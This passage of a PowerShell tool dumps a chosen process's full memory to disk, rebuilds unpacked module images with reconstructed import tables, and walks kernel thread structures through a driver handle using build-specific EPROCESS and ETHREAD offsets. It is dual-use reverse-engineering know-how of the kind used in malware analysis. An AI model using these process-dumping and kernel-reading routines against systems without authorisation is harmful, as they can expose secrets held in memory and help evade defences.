            if (-not $proc) { throw "Process '$ProcessName' not found." }
            $ProcessId = [int]$proc.Id
        }
        Write-Host "[*] Target PID: $ProcessId"

        $PROCESS_QUERY_INFORMATION = 0x0400
        $PROCESS_VM_READ           = 0x0010
        $MiniDumpWithFullMemory    = 2

        $hProc = $KHNtApi::OpenProcess(
            ($PROCESS_QUERY_INFORMATION -bor $PROCESS_VM_READ), $false, [uint32]$ProcessId)
        if ($hProc -eq [IntPtr]::Zero) {
            throw "OpenProcess failed: $([Runtime.InteropServices.Marshal]::GetLastWin32Error())"
        }

        $tempDmp = [IO.Path]::GetTempFileName() -replace '\.tmp$', '.dmp'
        $fs = [IO.FileStream]::new($tempDmp, [IO.FileMode]::Create, [IO.FileAccess]::ReadWrite)
        $hFile = $fs.SafeFileHandle.DangerousGetHandle()

        $ok = $KHNtApi::MiniDumpWriteDump(
            $hProc, $ProcessId, $hFile,
            $MiniDumpWithFullMemory,
            [IntPtr]::Zero, [IntPtr]::Zero, [IntPtr]::Zero)

        $fs.Close()
        $KHNtApi::CloseHandle($hProc) | Out-Null

        if (-not $ok) {
            throw "MiniDumpWriteDump failed: $([Runtime.InteropServices.Marshal]::GetLastWin32Error())"
        }

        $DumpPath = $tempDmp
        Write-Host "[+] Dump created: $DumpPath  ($([math]::Round((Get-Item $DumpPath).Length/1MB,1)) MB)"
    }

    try {
        # =============================================
        #  STEP 2 — Parse minidump & extract module
        # =============================================

        $dmpBytes = [IO.File]::ReadAllBytes($DumpPath)
        $ms = [IO.MemoryStream]::new($dmpBytes)
        $r  = [IO.BinaryReader]::new($ms)

        # Header
        $sig = $r.ReadUInt32()
        if ($sig -ne 0x504D444D) { throw "Not a valid minidump (sig=0x$($sig.ToString('X')))" }
        $r.ReadUInt16() | Out-Null; $r.ReadUInt16() | Out-Null
        $numStreams   = $r.ReadUInt32()
        $streamDirRva = $r.ReadUInt32()

        # Find streams
        $moduleListRva = 0; $memory64ListRva = 0
        for ($i = 0; $i -lt $numStreams; $i++) {
            $ms.Position = $streamDirRva + ($i * 12)
            $sType = $r.ReadUInt32(); $r.ReadUInt32() | Out-Null; $sRva = $r.ReadUInt32()
            if ($sType -eq 4) { $moduleListRva   = $sRva }
            if ($sType -eq 9) { $memory64ListRva = $sRva }
        }
        if ($moduleListRva   -eq 0) { throw 'No ModuleListStream' }
        if ($memory64ListRva -eq 0) { throw 'No Memory64ListStream' }

        # Module list
        $ms.Position = $moduleListRva
        $numModules  = $r.ReadUInt32()

        $modules = [System.Collections.Generic.List[PSCustomObject]]::new()
        for ($i = 0; $i -lt $numModules; $i++) {
            $ms.Position = $moduleListRva + 4 + ($i * 108)
            $baseAddr  = $r.ReadUInt64()
            $imageSize = $r.ReadUInt32()
            $r.ReadUInt32() | Out-Null; $r.ReadUInt32() | Out-Null
            $nameRva = $r.ReadUInt32()
            $ms.Position = $nameRva
            $nameLen   = $r.ReadUInt32()
            $nameBytes = $r.ReadBytes($nameLen)
            $name = [Text.Encoding]::Unicode.GetString($nameBytes).TrimEnd("`0")
            $modules.Add([PSCustomObject]@{
                Base = $baseAddr; Size = $imageSize
                Name = $name; ShortName = [IO.Path]::GetFileName($name)
            })
        }

        # Select target(s)
        if ($DumpAll) {
            # DumpAll — OutPath is a directory
            if (-not (Test-Path $OutPath)) { New-Item -ItemType Directory -Path $OutPath -Force | Out-Null }
            $targets = [System.Collections.Generic.List[PSCustomObject]]::new()
            foreach ($mod in $modules) {
                if ([int64]$mod.Base -lt 0) { continue }  # skip kernel-space
                $targets.Add($mod)
            }
            Write-Host "[*] DumpAll: $($targets.Count) user-mode modules to extract"
        } else {
            if ($ModuleName) {
                $target = $modules | Where-Object { $_.ShortName -ieq $ModuleName } | Select-Object -First 1
                if (-not $target) { throw "Module '$ModuleName' not found in dump" }
            } else {
                $target = $modules[0]
            }
            $targets = [System.Collections.Generic.List[PSCustomObject]]::new()
            $targets.Add($target)
            Write-Host "[*] Module: $($target.ShortName) @ 0x$($target.Base.ToString('X'))  Size=0x$($target.Size.ToString('X'))"
        }

        # Memory64 ranges
        $ms.Position = $memory64ListRva
        $numRanges = $r.ReadUInt64()
        $baseRva64 = $r.ReadUInt64()

        $memRanges = [System.Collections.Generic.List[PSCustomObject]]::new()
        for ($i = 0; $i -lt $numRanges; $i++) {
            $memRanges.Add([PSCustomObject]@{
                Start = $r.ReadUInt64(); Size = $r.ReadUInt64(); FileOffset = [uint64]0
            })
        }
        $fileOff = $baseRva64
        for ($i = 0; $i -lt $memRanges.Count; $i++) {
            $memRanges[$i].FileOffset = $fileOff
            $fileOff += $memRanges[$i].Size
        }

        # ReadVirtual (cross-range)
        $ReadVirtual = {
            param([uint64]$VA, [int]$Length)
            $buf = [byte[]]::new($Length)
            $bytesRead = 0; $curVA = $VA
            while ($bytesRead -lt $Length) {
                $found = $false
                foreach ($mr in $memRanges) {
                    $mrEnd = $mr.Start + $mr.Size
                    if ($curVA -ge $mr.Start -and $curVA -lt $mrEnd) {
                        $avail  = [int][Math]::Min($mrEnd - $curVA, $Length - $bytesRead)
                        $srcOff = [long]($mr.FileOffset + ($curVA - $mr.Start))
                        [Array]::Copy($dmpBytes, $srcOff, $buf, $bytesRead, $avail)
                        $bytesRead += $avail; $curVA += $avail; $found = $true; break
                    }
                }
                if (-not $found) {
                    $skip = [int][Math]::Min(0x1000, $Length - $bytesRead)
                    $bytesRead += $skip; $curVA += $skip
                }
            }
            return $buf
        }

        # =============================================
        #  STEP 3 — Build export map from all modules (once)
        # =============================================

        $exportMap = @{}

        foreach ($mod in $modules) {
            if ([int64]$mod.Base -lt 0) { continue }

            $hdr = & $ReadVirtual $mod.Base 4096
            if (-not $hdr -or $hdr[0] -ne 0x4D -or $hdr[1] -ne 0x5A) { continue }
            if ($hdr -isnot [byte[]]) { $hdr = [byte[]]$hdr }

            $elf = [BitConverter]::ToInt32($hdr, 0x3C)
            if ($elf -lt 0 -or $elf -gt 3800) { continue }
            $ohOff = $elf + 24
            $mg    = [BitConverter]::ToUInt16($hdr, $ohOff)
            $m64   = ($mg -eq 0x20B)

            $edOff  = if ($m64) { $ohOff + 112 } else { $ohOff + 96 }
            $edRva  = [BitConverter]::ToUInt32($hdr, $edOff)
            $edSize = [BitConverter]::ToUInt32($hdr, $edOff + 4)
            if ($edRva -eq 0) { continue }

            $edReadSize = [Math]::Min($edSize + 0x20000, $mod.Size - $edRva)
            if ($edReadSize -lt 40) { continue }
            $edData = & $ReadVirtual ($mod.Base + $edRva) $edReadSize
            if (-not $edData -or $edData.Length -lt 40) { continue }
            if ($edData -isnot [byte[]]) { $edData = [byte[]]$edData }

            $numFuncs = [BitConverter]::ToUInt32($edData, 20)
            $numNames = [BitConverter]::ToUInt32($edData, 24)
            $funcRva  = [BitConverter]::ToUInt32($edData, 28) - $edRva
            $nameRva  = [BitConverter]::ToUInt32($edData, 32) - $edRva
            $ordRva   = [BitConverter]::ToUInt32($edData, 36) - $edRva
            $ordBase  = [BitConverter]::ToUInt32($edData, 16)

            if ($funcRva -lt 0 -or $nameRva -lt 0 -or $ordRva -lt 0) { continue }

            $ordToName = @{}
            for ($n = 0; $n -lt $numNames; $n++) {
                $no = $nameRva + ($n * 4); $oo = $ordRva + ($n * 2)
                if (($no + 4) -gt $edData.Length -or ($oo + 2) -gt $edData.Length) { break }
                $fnRva  = [BitConverter]::ToUInt32($edData, $no) - $edRva
                $ordIdx = [BitConverter]::ToUInt16($edData, $oo)
                if ($fnRva -gt 0 -and $fnRva -lt $edData.Length) {
                    $end = $fnRva
                    while ($end -lt $edData.Length -and $edData[$end] -ne 0) { $end++ }
                    $ordToName[$ordIdx] = [Text.Encoding]::ASCII.GetString($edData, $fnRva, $end - $fnRva)
                }
            }

            for ($f = 0; $f -lt $numFuncs; $f++) {
                $fo = $funcRva + ($f * 4)
                if (($fo + 4) -gt $edData.Length) { break }
                $fRva = [BitConverter]::ToUInt32($edData, $fo)
                if ($fRva -eq 0) { continue }
                if ($fRva -ge $edRva -and $fRva -lt ($edRva + $edSize)) { continue }
                $runtimeVA = $mod.Base + $fRva
                $funcName  = if ($ordToName.ContainsKey($f)) { $ordToName[$f] } else { $null }
                $exportMap[$runtimeVA] = @($mod.ShortName, $funcName, ($f + $ordBase))
            }
        }
        Write-Host "[+] Export map: $($exportMap.Count) functions from $numModules modules"

        $exportSet = [System.Collections.Generic.HashSet[uint64]]::new()
        foreach ($k in $exportMap.Keys) { [void]$exportSet.Add([uint64]$k) }

        # =============================================
        #  STEP 4 — Process each target module
        # =============================================

        $successCount = 0
        $failCount    = 0

        foreach ($tgt in $targets) {
            $modLabel = $tgt.ShortName
            if ($DumpAll) { Write-Host "`n[*] ($($successCount + $failCount + 1)/$($targets.Count)) $modLabel @ 0x$($tgt.Base.ToString('X'))  Size=0x$($tgt.Size.ToString('X'))" }

            # Read module image from dump
            $imageBytes = & $ReadVirtual $tgt.Base $tgt.Size
            if ($imageBytes[0] -ne 0x4D -or $imageBytes[1] -ne 0x5A) {
                if ($DumpAll) { Write-Host "    [-] No MZ header — skipped"; $failCount++; continue }
                else          { throw 'Module image has no MZ header' }
            }

            # --- Parse PE & patch section headers ---
            $dosE_lfanew = [BitConverter]::ToInt32($imageBytes, 0x3C)
            if ($dosE_lfanew -lt 0 -or $dosE_lfanew -gt ($imageBytes.Length - 4)) {
                if ($DumpAll) { Write-Host "    [-] Invalid e_lfanew — skipped"; $failCount++; continue }
                else          { throw 'Invalid e_lfanew' }
            }
            $ntSig = [BitConverter]::ToUInt32($imageBytes, $dosE_lfanew)
            if ($ntSig -ne 0x00004550) {
                if ($DumpAll) { Write-Host "    [-] Invalid PE signature — skipped"; $failCount++; continue }
                else          { throw 'Invalid PE signature' }
            }

            $fileHeaderOff = $dosE_lfanew + 4
            $numSections   = [BitConverter]::ToUInt16($imageBytes, $fileHeaderOff + 2)
            $optHeaderSize = [BitConverter]::ToUInt16($imageBytes, $fileHeaderOff + 16)
            $optHeaderOff  = $fileHeaderOff + 20
            $magic         = [BitConverter]::ToUInt16($imageBytes, $optHeaderOff)
            $is64          = ($magic -eq 0x20B)
            $iatEntrySize  = if ($is64) { 8 } else { 4 }

            $sectionTableOff = $optHeaderOff + $optHeaderSize
            for ($s = 0; $s -lt $numSections; $s++) {
                $so = $sectionTableOff + ($s * 40)
                $vsize = [BitConverter]::ToUInt32($imageBytes, $so + 8)
                $va    = [BitConverter]::ToUInt32($imageBytes, $so + 12)
                $rawSz = [BitConverter]::ToUInt32($imageBytes, $so + 16)
                [Array]::Copy([BitConverter]::GetBytes([uint32][Math]::Max($vsize, $rawSz)), 0, $imageBytes, $so + 16, 4)
                [Array]::Copy([BitConverter]::GetBytes([uint32]$va), 0, $imageBytes, $so + 20, 4)
            }

            # --- Heuristic IAT scan & .nimport ---
            $importDirOff = if ($is64) { $optHeaderOff + 120 } else { $optHeaderOff + 104 }

            $secVAs    = [int[]]::new($numSections)
            $secVSizes = [int[]]::new($numSections)
            for ($s = 0; $s -lt $numSections; $s++) {
                $so = $sectionTableOff + ($s * 40)
                $secVAs[$s]    = [BitConverter]::ToUInt32($imageBytes, $so + 12)
                $secVSizes[$s] = [BitConverter]::ToUInt32($imageBytes, $so + 8)
            }

            $rawBlocks = [IatScanner]::Scan($imageBytes, $exportSet, $secVAs, $secVSizes, $numSections, $is64)

            # Convert to PS-friendly & group by DLL
            $dllImports = [ordered]@{}
            foreach ($rb in $rawBlocks) {
                foreach ($e in $rb.Item2) {
                    $resolved = $exportMap[$e.Item1]
                    $dll = $resolved[0]
                    if (-not $dllImports.Contains($dll)) {
                        $dllImports[$dll] = [System.Collections.Generic.List[object[]]]::new()
                    }
                    $dllImports[$dll].Add(@($resolved[1], $resolved[2], $e.Item2))
                }
            }

            $totalImports = 0
            foreach ($v in $dllImports.Values) { $totalImports += $v.Count }
            Write-Host "    [+] IAT: $totalImports imports from $($dllImports.Count) DLLs"

            if ($dllImports.Count -gt 0) {
                # Layout .nimport
                $descTableSize = ($dllImports.Count + 1) * 20
                $iltSize = 0; $dllNameSize = 0; $hintNameSize = 0

                foreach ($dll in $dllImports.Keys) {
                    $dllNameSize += $dll.Length + 1
                    $iltSize += ($dllImports[$dll].Count + 1) * $iatEntrySize
                    foreach ($f in $dllImports[$dll]) {
                        if ($f[0]) {
                            $hintNameSize += 2 + $f[0].Length + 1
                            if ($hintNameSize % 2 -ne 0) { $hintNameSize++ }
                        }
                    }
                }

                $nimportSize = [Math]::Ceiling(($descTableSize + $iltSize + $dllNameSize + $hintNameSize) / 0x1000) * 0x1000

                $lastSecOff = $sectionTableOff + (($numSections - 1) * 40)
                $lastSecVA  = [BitConverter]::ToUInt32($imageBytes, $lastSecOff + 12)
                $lastSecVSz = [BitConverter]::ToUInt32($imageBytes, $lastSecOff + 8)
                $nimportVA  = [Math]::Ceiling(($lastSecVA + $lastSecVSz) / 0x1000) * 0x1000

                # Build .nimport data
                $nimport = [byte[]]::new($nimportSize)
                $curIlt  = $descTableSize
                $curName = $descTableSize + $iltSize
                $curHN   = $curName + $dllNameSize
                $descIdx = 0

                foreach ($dll in $dllImports.Keys) {
                    $funcs = $dllImports[$dll]
                    $iltRvaForDesc = $nimportVA + $curIlt

                    foreach ($f in $funcs) {
                        if ($f[0]) {
                            $hnRva = [uint64]($nimportVA + $curHN)
                            if ($is64) { [Array]::Copy([BitConverter]::GetBytes($hnRva), 0, $nimport, $curIlt, 8) }
                            else       { [Array]::Copy([BitConverter]::GetBytes([uint32]$hnRva), 0, $nimport, $curIlt, 4) }
                            $curIlt += $iatEntrySize

                            [Array]::Copy([BitConverter]::GetBytes([uint16]$f[1]), 0, $nimport, $curHN, 2)
                            $curHN += 2
                            $nb = [Text.Encoding]::ASCII.GetBytes($f[0])
                            [Array]::Copy($nb, 0, $nimport, $curHN, $nb.Length)
                            $curHN += $nb.Length + 1
                            if ($curHN % 2 -ne 0) { $curHN++ }
                        } else {
                            $ordVal = if ($is64) { [uint64]$f[1] -bor 0x8000000000000000 }
                                      else       { [uint32]$f[1] -bor 0x80000000 }
                            if ($is64) { [Array]::Copy([BitConverter]::GetBytes($ordVal), 0, $nimport, $curIlt, 8) }
                            else       { [Array]::Copy([BitConverter]::GetBytes([uint32]$ordVal), 0, $nimport, $curIlt, 4) }
                            $curIlt += $iatEntrySize
                        }
                    }
                    $curIlt += $iatEntrySize  # null terminator

                    $dllNameRva = $nimportVA + $curName
                    $db = [Text.Encoding]::ASCII.GetBytes($dll)
                    [Array]::Copy($db, 0, $nimport, $curName, $db.Length)
                    $curName += $db.Length + 1

                    $dOff = $descIdx * 20
                    [Array]::Copy([BitConverter]::GetBytes([uint32]$iltRvaForDesc), 0, $nimport, $dOff, 4)
                    [Array]::Copy([BitConverter]::GetBytes([uint32]$dllNameRva),    0, $nimport, $dOff + 12, 4)
                    [Array]::Copy([BitConverter]::GetBytes([uint32]$funcs[0][2]),   0, $nimport, $dOff + 16, 4)
                    $descIdx++
                }

                # Assemble final image
                $finalSize = [Math]::Max($imageBytes.Length, $nimportVA + $nimportSize)
                $newImage  = [byte[]]::new($finalSize)
                [Array]::Copy($imageBytes, 0, $newImage, 0, $imageBytes.Length)
                [Array]::Copy($nimport, 0, $newImage, $nimportVA, $nimportSize)

                # .nimport section header
                $newSecOff = $sectionTableOff + ($numSections * 40)
                [Array]::Copy([Text.Encoding]::ASCII.GetBytes('.nimport'), 0, $newImage, $newSecOff, 8)
                [Array]::Copy([BitConverter]::GetBytes([uint32]$nimportSize), 0, $newImage, $newSecOff + 8,  4)
                [Array]::Copy([BitConverter]::GetBytes([uint32]$nimportVA),   0, $newImage, $newSecOff + 12, 4)
                [Array]::Copy([BitConverter]::GetBytes([uint32]$nimportSize), 0, $newImage, $newSecOff + 16, 4)
                [Array]::Copy([BitConverter]::GetBytes([uint32]$nimportVA),   0, $newImage, $newSecOff + 20, 4)
                [Array]::Copy([BitConverter]::GetBytes([int32]0xE0000060),    0, $newImage, $newSecOff + 36, 4)

                # Update PE headers
                [Array]::Copy([BitConverter]::GetBytes([uint16]($numSections + 1)), 0, $newImage, $fileHeaderOff + 2, 2)
                [Array]::Copy([BitConverter]::GetBytes([uint32]($nimportVA + $nimportSize)), 0, $newImage, $optHeaderOff + 56, 4)
                [Array]::Copy([BitConverter]::GetBytes([uint32]$nimportVA),       0, $newImage, $importDirOff, 4)
                [Array]::Copy([BitConverter]::GetBytes([uint32]$descTableSize),   0, $newImage, $importDirOff + 4, 4)

                $imageBytes = $newImage
            }

            # --- Write output ---
            if ($DumpAll) {
                $ext = [IO.Path]::GetExtension($modLabel)
                if (-not $ext) { $ext = '.dll' }
                $baseName = [IO.Path]::GetFileNameWithoutExtension($modLabel)
                $outFile  = Join-Path $OutPath "${baseName}_unpacked${ext}"
            } else {
                $outFile = $OutPath
            }

            [IO.File]::WriteAllBytes($outFile, $imageBytes)
            $outSize = (Get-Item $outFile).Length
            Write-Host "    [+] Written: $outFile  ($([math]::Round($outSize/1KB,1)) KB)"
            $successCount++
        }

        if ($DumpAll) {
            Write-Host "`n[+] Done: $successCount modules extracted, $failCount skipped -> $OutPath"
        }

    } finally {
        $r.Dispose()
        $ms.Dispose()
        if ($tempDmp -and (Test-Path $tempDmp)) { Remove-Item $tempDmp -Force }
    }
}
#endregion
#region Thread
<#
.SYNOPSIS
    Thread enumerator for KernelHelper no hardcoded offsets (except ThreadListHead).
    Disassembles ntoskrnl getter functions from disk via Resolve-ExportAddress.

.DESCRIPTION
    Requires: KernelHelper.ps1 already dot-sourced.
    Usage:
        $h = Get-DriverHandle KernelHelper -LoadService
        Get-ThreadInfo -Handle $h
        Get-ThreadInfo -Handle $h -ProcessID 4

.NOTES
    Uses ONLY these KernelHelper functions (all take -Handle):
      - Get-ProcessEprocess      - EPROCESS address for a PID
      - Read-KernelSafe          - kernel VA - managed byte[]
      - Read-KernelInt64Safe     - kernel VA - Int64
      - Resolve-ExportAddress    - ntoskrnl export - disk bytes
#>
function Get-FieldOffset {
    param(
        [string]$FunctionName,
        [hashtable[]]$Patterns,
        [int]$BytesToRead = 32
    )

    $export = $null
    try {
        $export = Resolve-ExportAddress -DllName ntoskrnl.exe -FunctionName $FunctionName -BytesToRead $BytesToRead -ErrorAction Stop
    } catch { return $null }

    if (-not $export -or -not $export.Bytes) { return $null }
    $b = $export.Bytes

    for ($i = 0; $i -lt ($b.Length - 8); $i++) {
        foreach ($pat in $Patterns) {
            $pfx = $pat.Prefix
            $ok = $true
            for ($j = 0; $j -lt $pfx.Length; $j++) {
                if (($i + $j) -ge $b.Length -or $b[$i + $j] -ne $pfx[$j]) { $ok = $false; break }
            }
            if ($ok) {
                $dp = $i + $pat.DispOffset
                if (($dp + 4) -le $b.Length) {
                    return [BitConverter]::ToInt32($b, $dp)
                }
            }
        }
    }
    return $null
}
function Get-ThreadInfo {
    param(
        [Parameter(Mandatory)]
        [IntPtr]$Handle,

        [Int32]$ProcessID = $PID,

        [switch]$Format
    )

    Assert-KernelHandle $Handle
    $build = [int](Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion").CurrentBuild

    #Write-Host "[*] Resolving offsets from ntoskrnl exports..." -ForegroundColor Cyan

    # Common instruction patterns
    $MovRaxRcx = @(
        @{ Prefix = @(0x48, 0x8B, 0x81); DispOffset = 3 }
        @{ Prefix = @(0x48, 0x8B, 0x91); DispOffset = 3 }
    )
    $LeaRaxRcx = @(
        @{ Prefix = @(0x48, 0x8D, 0x81); DispOffset = 3 }
    )
    $MovzxByte = @(
        @{ Prefix = @(0x0F, 0xB6, 0x81); DispOffset = 3 }
        @{ Prefix = @(0x0F, 0xB6, 0x41); DispOffset = 3 }
    )
    $MovsxByte = @(
        @{ Prefix = @(0x0F, 0xBE, 0x81); DispOffset = 3 }
        @{ Prefix = @(0x0F, 0xBE, 0x41); DispOffset = 3 }
    )

    # -- EPROCESS --
    $UniqueProcessId     = Get-FieldOffset 'PsGetProcessId'                            $MovRaxRcx
    $ActiveProcessLinks  = if ($UniqueProcessId) { $UniqueProcessId + 8 } else { $null }
    $ImageFileName       = Get-FieldOffset 'PsGetProcessImageFileName'                  $LeaRaxRcx
    $Peb                 = Get-FieldOffset 'PsGetProcessPeb'                            $MovRaxRcx
    $ParentPID           = Get-FieldOffset 'PsGetProcessInheritedFromUniqueProcessId'   $MovRaxRcx
    $Wow64Process        = Get-FieldOffset 'PsGetProcessWow64Process'                   $MovRaxRcx

    # -- ETHREAD / KTHREAD --
    $CreateTime          = Get-FieldOffset 'PsGetThreadCreateTime'                      $MovRaxRcx
    $ThreadListEntry     = if ($CreateTime) { $CreateTime + 0xB8 } else { $null }
    $UniqueThread        = Get-FieldOffset 'PsGetThreadId'                               $MovRaxRcx
    $ThreadProcessId     = Get-FieldOffset 'PsGetThreadProcessId'                        $MovRaxRcx
    $Teb                 = Get-FieldOffset 'PsGetThreadTeb'                              $MovRaxRcx

    $PreviousMode = Get-FieldOffset 'ExGetPreviousMode' -BytesToRead 64 -Patterns @(
        @{ Prefix = @(0x0F, 0xB6, 0x80); DispOffset = 3 }
        @{ Prefix = @(0x0F, 0xB6, 0x81); DispOffset = 3 }
        @{ Prefix = @(0x8A, 0x80);       DispOffset = 2 }
        @{ Prefix = @(0x8A, 0x81);       DispOffset = 2 }
        @{ Prefix = @(0x8A, 0x88);       DispOffset = 2 }
    )

    $CrossThreadFlags = Get-FieldOffset 'PsIsThreadTerminating' -Patterns @(
        @{ Prefix = @(0xF7, 0x81); DispOffset = 2 }
        @{ Prefix = @(0xF6, 0x81); DispOffset = 2 }
    )
    if ($null -eq $CrossThreadFlags -or $CrossThreadFlags -lt 0x100) {
        # CrossThreadFlags is in the ETHREAD portion (after KTHREAD), so offset must be large
        # Verified from Vergilius Project + moon-struct crate offset tables
        $CrossThreadFlags = switch ($true) {
            ($build -ge 26100) { 0x5A0; break }   # Win11 24H2/26H2
            ($build -ge 22000) { 0x560; break }   # Win11 21H2/22H2/23H2
            ($build -ge 19041) { 0x510; break }   # Win10 20H1-22H2
            ($build -ge 18362) { 0x6E0; break }   # Win10 1903/1909
            ($build -ge 17134) { 0x6D0; break }   # Win10 1803/1809
            ($build -ge 16299) { 0x6D0; break }   # Win10 1709
            ($build -ge 15063) { 0x6C8; break }   # Win10 1703
            ($build -ge 14393) { 0x6C0; break }   # Win10 1607
            default            { 0x510 }
        }
        #Write-Host "    [!] CrossThreadFlags: fallback 0x$($CrossThreadFlags.ToString('X'))" -ForegroundColor Yellow
    }

    $State = Get-FieldOffset 'KeGetThreadState' $MovzxByte
    if ($null -eq $State) {
        $State = if ($build -ge 14393) { 0x184 } elseif ($build -ge 10240) { 0x164 } else { 0x184 }
        #Write-Host "    [!] State: fallback 0x$($State.ToString('X'))" -ForegroundColor Yellow
    }
    # WaitReason no exported getter; build-specific
    # Verified from Geoff Chappell: 0x283 for all builds 19041+ (Win10 2004 through Win11 26H2)
    $WaitReason = switch ($true) {
        ($build -ge 19041) { 0x283; break }   # Win10 20H1+ and all Win11
        ($build -ge 18362) { 0x26B; break }   # Win10 1903/1909
        ($build -ge 14393) { 0x26B; break }   # Win10 1607-1809
        default            { 0x283 }
    }

    $Priority = Get-FieldOffset 'KeQueryPriorityThread' $MovsxByte
    if ($null -eq $Priority -or $Priority -gt 0x200 -or $Priority -lt 0x20) {
        $Priority = if ($build -ge 14393) { 0x067 } elseif ($build -ge 10240) { 0x057 } else { 0x067 }
        #Write-Host "    [!] Priority: fallback 0x$($Priority.ToString('X'))" -ForegroundColor Yellow
    }

    $BasePriority = Get-FieldOffset 'KeQueryBasePriorityThread' $MovsxByte
    if ($null -eq $BasePriority) {
        # Verified from Geoff Chappell: 0x233 for all builds 19041+ (Win10 2004 through Win11 26H2)
        $BasePriority = switch ($true) {
            ($build -ge 19041) { 0x233; break }   # Win10 20H1+ and all Win11
            ($build -ge 14393) { 0x066; break }
            default            { 0x233 }
        }
        #Write-Host "    [!] BasePriority: fallback 0x$($BasePriority.ToString('X'))" -ForegroundColor Yellow
    }

    # ThreadListHead no exported getter
    $ThreadListHead = switch ($true) {
        ($build -ge 26100) { 0x370; break }
        ($build -ge 19041) { 0x5E0; break }
        ($build -ge 18362) { 0x488; break }
        ($build -ge 14393) { 0x488; break }
        ($build -ge 10240) { 0x480; break }
        default            { 0x5E0 }
    }

    # -- Print --
    $offTable = [ordered]@{
        UniqueProcessId    = $UniqueProcessId;     ActiveProcessLinks = $ActiveProcessLinks
        ImageFileName      = $ImageFileName;       Peb = $Peb
        ParentPID          = $ParentPID;           Wow64Process = $Wow64Process
        ThreadListHead     = $ThreadListHead;      CreateTime = $CreateTime
        ThreadListEntry    = $ThreadListEntry;     UniqueThread = $UniqueThread
        State              = $State;               WaitReason = $WaitReason
        Priority           = $Priority;            BasePriority = $BasePriority
        Teb                = $Teb;                 PreviousMode = $PreviousMode
        CrossThreadFlags   = $CrossThreadFlags
    }
    #Write-Host "`n[+] Offsets:" -ForegroundColor Green
    foreach ($kv in $offTable.GetEnumerator()) {
        $v = if ($null -ne $kv.Value) { "0x{0:X}" -f $kv.Value } else { "FAILED" }
        #Write-Host ("    {0,-22} = {1}" -f $kv.Key, $v) -ForegroundColor $(if ($null -ne $kv.Value) {"White"} else {"Red"})
    }

    # -- Critical check --
    if ($null -eq $ThreadListEntry -or $null -eq $CreateTime -or $null -eq $UniqueThread) {
        Write-Error "Critical offset(s) failed."
        return
    }

    # -- EPROCESS --
    $eproc = Get-ProcessEprocess -Handle $Handle -ProcessId $ProcessID
    if (-not $eproc.Status.Success -or $eproc.EprocessAddress -eq 0) {
        Write-Error "EPROCESS failed for PID $ProcessID  (NTSTATUS $($eproc.Status.NTSTATUS))"
        return
    }
    $ep = $eproc.EprocessAddress
    #Write-Host "`n[+] EPROCESS = 0x$($ep.ToString('X'))  PID = $ProcessID" -ForegroundColor Green

    # Process info
    $procName = "?"
    if ($ImageFileName) {
        $nb = Read-KernelSafe -Handle $Handle -VA ($ep + $ImageFileName) -Size 15
        if ($nb) { $procName = [Text.Encoding]::ASCII.GetString($nb).Trim("`0") }
    }
    $ppid = if ($ParentPID) { Read-KernelInt64Safe -Handle $Handle -VA ($ep + $ParentPID) } else { "?" }
    $wow  = if ($Wow64Process) { (Read-KernelInt64Safe -Handle $Handle -VA ($ep + $Wow64Process)) -ne 0 } else { "?" }
    $pebV = if ($Peb) { "0x{0:X}" -f (Read-KernelInt64Safe -Handle $Handle -VA ($ep + $Peb)) } else { "?" }
    #Write-Host "[+] $procName  PPID=$ppid  Wow64=$wow  PEB=$pebV" -ForegroundColor Green

    # -- Lookup tables --
    $StateNames = @('Initialized','Ready','Running','Standby','Terminated',
                     'Waiting','Transition','DeferredReady','GateWaitObsolete')
    $WaitNames  = @('Executive','FreePage','PageIn','PoolAllocation','DelayExecution',
        'Suspended','UserRequest','WrExecutive','WrFreePage','WrPageIn',
        'WrPoolAllocation','WrDelayExecution','WrSuspended','WrUserRequest',
        'WrEventPair','WrQueue','WrLpcReceive','WrLpcReply','WrVirtualMemory',
        'WrPageOut','WrRendezvous','WrKeyedEvent','WrTerminated','WrProcessInSwap',
        'WrCpuRateControl','WrCalloutStack','WrKernel','WrResource','WrPushLock',
        'WrMutex','WrQuantumEnd','WrDispatchInt','WrPreempted','WrYieldExecution',
        'WrFastMutex','WrGuardedMutex','WrRundown','WrAlertByThreadId','WrDeferredPreempt')

    # -- Walk threads --
    #Write-Host "[*] Walking thread list..." -ForegroundColor Cyan
    $headAddr = $ep + $ThreadListHead
    $flink    = Read-KernelInt64Safe -Handle $Handle -VA $headAddr

    $threads = [System.Collections.Generic.List[PSCustomObject]]::new()
    $guard   = 0
    $oldest  = [UInt64]::MaxValue
    $mainIdx = -1

    while ($flink -ne $headAddr -and $flink -ne 0 -and $guard -lt 1024) {
        $guard++
        $pt = $flink - $ThreadListEntry

        $tid  = Read-KernelInt64Safe -Handle $Handle -VA ($pt + $UniqueThread)
        $ct   = [UInt64](Read-KernelInt64Safe -Handle $Handle -VA ($pt + $CreateTime))
        $ctS  = try { [DateTime]::FromFileTime($ct).ToString("dd/MM/yyyy HH:mm:ss.fff") } catch { "?" }
        if ($ct -gt 0 -and $ct -lt $oldest) { $oldest = $ct; $mainIdx = $guard - 1 }

        # 1-byte reads via Read-KernelSafe
        $sb = Read-KernelSafe -Handle $Handle -VA ($pt + $State) -Size 1
        $sv = if ($null -ne $sb -and $sb.Length -gt 0) { $sb[0] } else { 0 }
        $stStr = if ($sv -lt $StateNames.Count) { "$sv ($($StateNames[$sv]))" } else { "$sv" }

        $wb = Read-KernelSafe -Handle $Handle -VA ($pt + $WaitReason) -Size 1
        $wv = if ($null -ne $wb -and $wb.Length -gt 0) { $wb[0] } else { 0 }
        $wrStr = if ($wv -lt $WaitNames.Count) { $WaitNames[$wv] } else { "?($wv)" }

        $pb = Read-KernelSafe -Handle $Handle -VA ($pt + $Priority) -Size 1
        $priStr = if ($null -ne $pb -and $pb.Length -gt 0) { "$($pb[0])" } else { "?" }

        $bb = Read-KernelSafe -Handle $Handle -VA ($pt + $BasePriority) -Size 1
        $bpStr = if ($null -ne $bb -and $bb.Length -gt 0) { "$($bb[0])" } else { "?" }

        $pmStr = "?"
        if ($PreviousMode) {
            $pmb = Read-KernelSafe -Handle $Handle -VA ($pt + $PreviousMode) -Size 1
            if ($null -ne $pmb -and $pmb.Length -gt 0) { $pmStr = if ($pmb[0] -eq 0) { "Kernel" } else { "User" } }
        }

        $tebStr = "?"
        if ($Teb) { $tebStr = "0x{0:X}" -f (Read-KernelInt64Safe -Handle $Handle -VA ($pt + $Teb)) }

        $flagStr = ""
        if ($CrossThreadFlags) {
